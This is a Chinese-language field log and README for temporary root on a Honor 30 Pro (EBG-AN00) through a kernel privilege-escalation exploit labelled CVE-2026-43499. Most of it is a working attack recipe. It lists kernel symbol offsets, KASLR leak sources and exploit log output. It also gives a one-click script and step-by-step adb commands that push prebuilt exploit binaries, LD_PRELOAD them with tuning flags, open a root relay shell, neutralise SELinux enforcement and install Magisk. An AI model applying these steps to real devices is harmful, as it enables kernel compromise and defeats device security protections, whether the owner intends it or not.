# EBG-AN00 临时 root 实测记录（2026-12-11）

> 用 NOH-AN00 项目的思路，借助 `WM-BT/IonStack-EBG`（同 CVE、同机型适配）在
> **荣耀 30 Pro / EBG-AN00** 上跑通了临时 root + Magisk 31.1。
> 本文件只记录**实测事实**与可复现步骤；原理见 `EBG-ADAPTATION.md`。

## 1. 设备实测

| 项 | 值 |
|---|---|
| 型号 | EBG-AN00（荣耀 30 Pro，Kirin 990 5G） |
| 系统 | HarmonyOS 4.2.0.121(C00E121R4P4)，Android 12 / API 31 |
| 内核 | `5.10.43 #1 SMP PREEMPT Thu Nov 27 14:40:58 CST 2025`，clang 12.0.7 |
| 关键配置 | `CONFIG_CFI_CLANG=y`、`CONFIG_HW_FUTEX_PI=y`、`CONFIG_HKIP_*`、`CONFIG_HARDENED_USERCOPY=y`、**`CONFIG_PANIC_ON_OOPS=y`**、39-bit VA、**无 CONFIG_KPROBES** |
| 起手权限 | shell `uid=2000`，SELinux Enforcing，BL 锁定 |
| 可用泄漏面 | **`/proc/sys/kernel/perf_event_paranoid = -1`**、`/proc/config.gz` 可读、tracefs 可写（slide 泄漏用） |
| 不可用 | `/proc/kallsyms`、`/proc/iomem`、`/proc/misc`、`kptr_restrict` 均被拒 |

设备配置与 NOH（Mate 40 Pro）同构，但 SoC 是 Kirin 990、偏移表完全不同 —— **NOH 的
`target.h` 一个都不能套**。

## 2. 结论

✅ **完全可用**：`uid=0` + hvc3 真 permissive + Magisk 31.1 live 安装 + `su`。
EBG-AN00 的 `target.h` 偏移与本机 **5/5 逐项 MATCH**（见 §4），说明该镜像与
IonStack-EBG 的适配基线是同一份内核（我们的 build 日期 Nov 27 2025 也命中）。

## 3. 实测证据（本次会话）

```
$ adb shell su -c id
uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell) context=u:r:shell:s0

$ adb shell /debug_ramdisk/magisk -v
31.1:MAGISK:R          # magiskd 运行中（pidof magiskd 有值）

$ adb shell su -c 'mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK'
MOUNT_OK               # 真 permissive（getenforce 仍显示 Enforcing，属设计如此）

$ adb shell /data/local/tmp/hu -c id
uid=0(root) ...        # exploit 自带 relay 通道（提权后立刻可用，装 Magisk 前用）
```

exploit 日志（`/data/local/tmp/run.out`）关键行：

```
[+] slide-kaslr-ok source=forced base=ffffffecc0280000
[*] exp64 payload value=ffffff8184f0a180 ... write_target=ffffffecc3d83108   # = base+ASHMEM_MISC_FOPS_OFF
[+] cfi: ... / [+] ADB_VERIFY real_cred=...cred=... (expected init_cred)      # 偏移自证
[*] fk3: worker go uid=0 ... [+] rootsvc: service sid=73 installed
[+] hvc3: redirect live (nprim=3816 nodes=10 ALL permissive)
[+] exploit completed attempt=1/2 elapsed_ms=47300
```

## 4. 偏移自校验（运行期 /proc/kallsyms vs target.h）

`_text = 0xffffffecc0280000`（slide 泄漏值与 kallsyms 一致）

| 符号 | 实测地址 | base + target.h 偏移 | 结果 |
|---|---|---|---|
| security_hook_heads | `...c28a09f8` | `...c28a09f8` (0x26209f8) | MATCH |
| ashmem_misc | `...c3d830f8` | `...c3d830f8` (0x3b030f8) | MATCH |
| ashmem_fops | `...c3152bd0` | `...c3152bd0` (0x2ed2bd0) | MATCH |
| init_cred | `...c37246a8` | `...c37246a8` (0x34a46a8) | MATCH |
| selinux_state | `...c4093ae8` | `...c4093ae8` (0x3e13ae8) | MATCH |

## 5. 一键脚本

在仓库根目录执行：

```bash
bash ebg-temproot.sh              # 重启 -> 提权 -> 自检 -> Magisk -> su 授权 -> 自检
bash ebg-temproot.sh --no-magisk  # 只要临时 root
bash ebg-temproot.sh --no-reboot  # 本 boot 还没打过链时用（否则必然失败）
```

依赖 `../_ebg/IonStack-EBG-main/`（上游仓库，GPL-3.0，含预编译 `repro/bin/`）。
脚本是对下面「手动步骤」的封装，各步均已在本机单独跑通；单次端到端尚未连续验证
（验证它需要先重启，会清掉当前 root）。

### 手动步骤（等价）

```powershell
# 0) 重启后确认 boot_completed=1
adb push .../repro/bin/cve-2026-43499 /data/local/tmp/cve_ebg.so
adb push .../repro/bin/hu            /data/local/tmp/hu
adb push .../repro/bin/slide-ebg.so  /data/local/tmp/slideonly.so
adb shell 'chmod 755 /data/local/tmp/cve_ebg.so /data/local/tmp/hu /data/local/tmp/slideonly.so'

# 1) KASLR base
adb shell 'cd /data/local/tmp; FOPS_PAGE_DRY_RUN=1 LD_PRELOAD=/data/local/tmp/slideonly.so /system/bin/true > /data/local/tmp/slideout.log 2>&1'
# 取 base= 那行

# 2) 提权（detached）
adb shell 'cd /data/local/tmp; nohup setsid sh -c "LD_PRELOAD=/data/local/tmp/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 SLIDE_BASE=0x<base> /system/bin/true" > /data/local/tmp/run.out 2>&1 < /dev/null &'

# 3) 等 40~90s，验 root
adb shell '/data/local/tmp/hu -c id'        # uid=0

# 4) Magisk live 安装（setup 会 stop 框架，必须 detached）
adb push .../repro/payload/magisk-payload/arm64-v8a/* /data/local/tmp/magisk-adb/
adb push .../repro/payload/magisk-payload/assets/*    /data/local/tmp/magisk-adb/assets/
adb push .../repro/payload/magisk-43499-device.sh     /data/local/tmp/magisk-adb/setup.sh
adb shell '/data/local/tmp/hu -c "sh /data/local/tmp/magisk-adb/setup.sh up"'   # 或 setsid 后台
# 等 /debug_ramdisk/magisk 出现

# 5) 给 shell 授权 su
adb shell '/data/local/tmp/hu -c "/debug_ramdisk/magisk --sqlite \"INSERT OR REPLACE INTO policies(uid,policy,until,logging,notification) VALUES(2000,2,0,1,1)\""'
adb shell 'su -c id'
```

## 6. 踩坑 / 限制（实测）

| 现象 | 说明 / 处置 |
|---|---|
| `adb pull /data/local/tmp/x` 报 stat 失败 | Git Bash 把 `/data/...` 转成 Windows 路径 —— 必须 `export MSYS_NO_PATHCONV=1`（脚本已带） |
| 每个 boot 只能成功一次 | 成功后 `ashmem_misc.fops` 已被改写；再次运行会写 `.cve_miscfops_poison` 并拒绝，**下次必须重启** |
| 单轮成功率 | 旧预编译约 50%；§8 重编版带 ENOTTY 同 boot 重试门，实测连续 4/4。失败直接重启重跑 |
| `hu` 通道 vs `su` | `hu` 走 exploit 的抽象 socket（`wlz_hu_v3`），重启即死；`su` 走 magiskd，重启也死（live 安装），但同一 boot 内更稳 |
| `hu deploy ok=0` | `/dev/.hagisk_dev` 的 mkdir 在 permissive 生效前被拒；不影响 `hu -c`（走 socket），只是没有文件通道 |
| `SVC_PERM` 必须为 1 | 否则 mount 被拒，Magisk 装不上 |
| `SKIP_CGROUP=1` 必须 | 本机写 cgroup.procs 会 panic |
| `getenforce` 仍 Enforcing | 预期：hvc3 是行为层 permissive（假 policydb），不是全局 selinux=0 |
| 失败时可能软重启 | `CONFIG_PANIC_ON_OOPS=y`，写错目标即 panic；数据无风险，等它起来重跑即可 |
| Zygisk / LSPosed | 本脚本只到 Magisk；上游 `repro/一键root.sh` 已含 Zygisk Next + LSPosed 2.2.0（`oc_zygisk.sh`/`zy0.sh`），设备已实测 |
| 无持久化 | 重启后 root/Magisk 全丢；要「开机自动恢复」需另写 EBG 版 watcher |
| 其它 root 管理器 | 内核态不可行（KernelSU/APatch：BL 锁 + MODULE_SIG_FORCE + HKIP，无源码）；用户态可行 = Magisk 谱系 / exploit 会话级 / Shizuku |

## 7. 文件

| 路径 | 内容 |
|---|---|
| `../ebg-temproot.sh` | 一键脚本（本文件 §5 的封装） |
| `../_ebg/IonStack-EBG-main/` | 上游适配仓库（exploit 源码 `lion-port/`、预编译 `repro/bin/`、Magisk payload） |
| `../_ebg/config.gz` / `../_ebg/config_filtered.txt` | 设备 `/proc/config.gz` 及关键配置过滤结果 |
| `../_ebg/run/` | 本次会话日志（`final_evidence.txt`、`prev/` 为 01:03 首轮成功记录） |
| `../patches/EBG-AN00-enotty-gate.patch` | 本地重编 cve 的 ENOTTY 门（qwe28256/IonStack-HW@f4bca6e） |
| `../_ebg/IonStack-EBG-main/repro/bin/` | 本地重编 `cve-2026-43499`/`hu`，旧版备份 `.orig` |

## 8. 优化记录

重编、ENOTTY 重试门与脚本修复见 [OPTIMIZATION.md](OPTIMIZATION.md)。
